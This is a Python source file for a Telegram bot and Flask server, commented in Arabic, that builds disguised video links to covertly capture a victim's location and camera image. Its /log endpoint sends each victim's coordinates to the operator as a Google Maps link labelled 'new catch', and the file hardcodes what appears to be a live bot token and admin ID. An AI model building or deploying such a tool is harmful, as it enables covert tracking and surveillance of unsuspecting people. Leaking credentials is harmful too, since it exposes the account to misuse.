import telebot
from flask import Flask, render_template, request, jsonify
from flask_cors import CORS
from threading import Thread
import os

# --- الإعدادات ---
BOT_TOKEN = "7841848440:AAHtuk7_YnHnhy9ICjZ6qkdtHboTVtLYQGI"
ADMIN_ID = 6938379869 

app = Flask(__name__)
CORS(app)
bot = telebot.TeleBot(BOT_TOKEN)

# تخزين الإعدادات (موقع/صورة)
user_configs = {}

def get_main_markup(uid):
    cfg = user_configs.setdefault(uid, {"loc": False, "img": False})
    l_icon = "✅" if cfg["loc"] else "❌"
    i_icon = "✅" if cfg["img"] else "❌"
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        telebot.types.InlineKeyboardButton(f"سحب موقع : {l_icon}", callback_data="t_loc"),
        telebot.types.InlineKeyboardButton(f"سحب صوره : {i_icon}", callback_data="t_img"),
        telebot.types.InlineKeyboardButton("🚀 إنشاء الرابط", callback_data="ask_link")
    )
    return markup

@bot.message_handler(commands=['start'])
def start(message):
    bot.send_message(message.chat.id, "⚙️ لوحة التحكم (Render Version):", reply_markup=get_main_markup(message.chat.id))

@bot.callback_query_handler(func=lambda c: c.data.startswith("t_"))
def toggle(c):
    uid = c.from_user.id
    feature = c.data.split("_")[1]
    user_configs[uid][feature] = not user_configs[uid][feature]
    bot.edit_message_reply_markup(uid, c.message.message_id, reply_markup=get_main_markup(uid))

@bot.callback_query_handler(func=lambda c: c.data == "ask_link")
def ask_link(c):
    # هنا ستضع رابط الـ Web Service الذي سيعطيك إياه موقع Render لاحقاً
    # سأقوم بتحديثه لك بمجرد أن تنتهي من الرفع
    bot.send_message(c.from_user.id, "🔗 أرسل رابط الفيديو المراد التمويه به:")

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/log', methods=['POST'])
def log():
    data = request.json
    bot.send_message(ADMIN_ID, f"🎯 صيد جديد:\n🌐 الموقع: https://www.google.com/maps?q={data.get('lat')},{data.get('lon')}\n👤 ID: {data.get('u')}")
    return jsonify({"status": "ok"})

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    Thread(target=lambda: app.run(host='0.0.0.0', port=port)).start()
    bot.polling(none_stop=True)